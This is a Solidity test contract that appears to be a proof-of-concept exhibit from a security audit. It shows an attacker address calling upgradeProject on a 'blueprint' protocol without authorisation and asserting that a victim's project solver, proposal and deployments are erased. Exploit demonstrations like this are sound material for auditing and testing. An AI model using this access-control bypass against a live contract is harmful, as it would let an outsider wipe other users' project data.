// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_234_L06_r1 is ExhibitHarness {
    address internal victim = address(0xBEEF);
    address internal attacker = address(0xBAD);

    function _setupWhitelistedAgent() private returns (bytes32 reqID) {
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(victim);
        nft.mint(victim, 1);

        vm.prank(victim);
        reqID = blueprint.createAgentWithWhitelistUsers(
            projectId,
            "base64Proposal",
            address(0),
            "https://server",
            1
        );
    }

    function exploit() internal override {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        bytes32 reqID = _setupWhitelistedAgent();
        require(reqID != bytes32(0), "agent creation failed");

        (, , bytes32[] memory depsBefore) = blueprint.getProjectInfo(projectId);
        assertEq(depsBefore.length, 1, "setup deployment missing");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", projectId);
        vm.prank(attacker);
        bool ok = _bypass("anyoneUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (address solverAfter, bytes32 propAfter, bytes32[] memory depsAfter) =
            blueprint.getProjectInfo(projectId);
        assertEq(solverAfter, address(0), "solver not erased");
        assertEq(propAfter, bytes32(0), "proposal not erased");
        assertEq(depsAfter.length, 0, "deployment not erased");
    }
}
